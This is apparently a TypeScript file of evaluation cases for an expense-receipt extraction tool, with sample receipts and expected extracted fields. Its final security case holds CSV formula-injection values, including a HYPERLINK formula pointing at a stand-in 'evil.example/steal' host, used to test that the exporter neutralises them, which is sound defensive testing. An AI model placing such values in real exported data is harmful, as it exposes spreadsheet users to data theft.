import type { DocumentKind } from '@/lib/schemas/record';

/**
 * Evaluation cases.
 *
 * These encode the failure modes that matter for this product, not just the
 * happy path. The runnable harness (run.ts) checks the deterministic pipeline
 * (the offline heuristic + the guardrail/validator layer + the CSV exporter),
 * so `npm run eval` is free and reproducible in CI.
 *
 * `aiOnlyNotes` records behaviour we expect from the *model* that the offline
 * heuristic cannot achieve (e.g. recovering the original sender from a
 * forwarded email). These are documented in docs/evals.md and are the things
 * you would assert when running the same cases against Claude.
 */

export type ExtractionExpectation = {
  isExpenseEvidence?: boolean;
  amount?: number | null;
  date?: string | null;
  vatAmount?: number | null;
  merchantPresent?: boolean;
  categorySuggested?: boolean;
  reviewRequired?: boolean;
  missingFieldsInclude?: string[];
};

export type ExtractionCase = {
  id: string;
  title: string;
  kind: DocumentKind;
  input: string;
  expect: ExtractionExpectation;
  aiOnlyNotes?: string[];
};

export const EXTRACTION_CASES: ExtractionCase[] = [
  {
    id: 'case-1-clear-receipt',
    title: 'Clear receipt — all fields legible',
    kind: 'receipt',
    input: `SCREWFIX DIRECT LTD
03/04/2025  14:22
1 x Makita 18V Combi Drill        129.99
Subtotal (net)                    128.72
VAT @ 20%                          25.74
TOTAL                            £154.46`,
    expect: {
      isExpenseEvidence: true,
      amount: 154.46,
      date: '2025-04-03',
      merchantPresent: true,
      categorySuggested: true,
    },
    aiOnlyNotes: [
      'Merchant normalised to "Screwfix" (not "SCREWFIX DIRECT LTD")',
      'vatAmount extracted as 25.74 with high confidence',
      'All confidences high → no review required',
    ],
  },
  {
    id: 'case-2-missing-vat',
    title: 'Invoice with no separable VAT line',
    kind: 'invoice',
    input: `Brightline Web Studio
Invoice no: BWS-2025-0098
Date: 12/03/2025
Website maintenance retainer (March)     450.00
Domain renewal                            14.00
Amount due:                             £464.00`,
    expect: {
      amount: 464.0,
      date: '2025-03-12',
      vatAmount: null,
      missingFieldsInclude: ['VAT amount'],
    },
    aiOnlyNotes: [
      'vatAmount stays null (not invented) and confidence is not falsely high',
      'No review forced by missing VAT alone — many small traders are not VAT registered',
    ],
  },
  {
    id: 'case-3-forwarded-email-attachment',
    title: 'Forwarded email referencing a missing attachment',
    kind: 'email',
    input: `From: Jordan Lee <jordan.lee@example.com>
Subject: Fwd: Your Toolstation order TS-88421

---------- Forwarded message ----------
From: Toolstation <orders@toolstation.com>
Subject: Your Toolstation order TS-88421

Your VAT invoice is attached as a PDF.
Order total: £72.30
Please see the attached invoice for the full VAT breakdown.`,
    expect: {
      isExpenseEvidence: true,
      amount: 72.3,
      date: null,
    },
    aiOnlyNotes: [
      'Original sender (Toolstation) is preserved as the merchant, not the forwarder (Jordan Lee)',
      'Attachment referenced but absent → flagged so the user knows the PDF still needs attaching',
    ],
  },
  {
    id: 'case-4-ambiguous-expense',
    title: 'Ambiguous expense — category not determinable',
    kind: 'receipt',
    input: `Costa Coffee
High Street
22/05/2025
Flat White            3.40
TOTAL                £4.85
Card`,
    expect: {
      amount: 4.85,
      date: '2025-05-22',
      categorySuggested: false,
      reviewRequired: true,
    },
    aiOnlyNotes: [
      'A category may be suggested but never treated as final',
      'Business-vs-personal is left to the user — coffee could be either',
    ],
  },
];

/**
 * Case 5 is a security case, not an extraction case: a merchant name crafted to
 * trigger spreadsheet formula execution. The harness runs it against the CSV
 * exporter directly. See lib/exports/csv.ts and docs/security-notes.md.
 */
export const CSV_INJECTION_CASE = {
  id: 'case-5-csv-injection',
  title: 'Malicious CSV content is neutralised on export',
  maliciousMerchant: '=HYPERLINK("http://evil.example/steal","Click")',
  maliciousNote: '@SUM(1+1)*cmd',
};
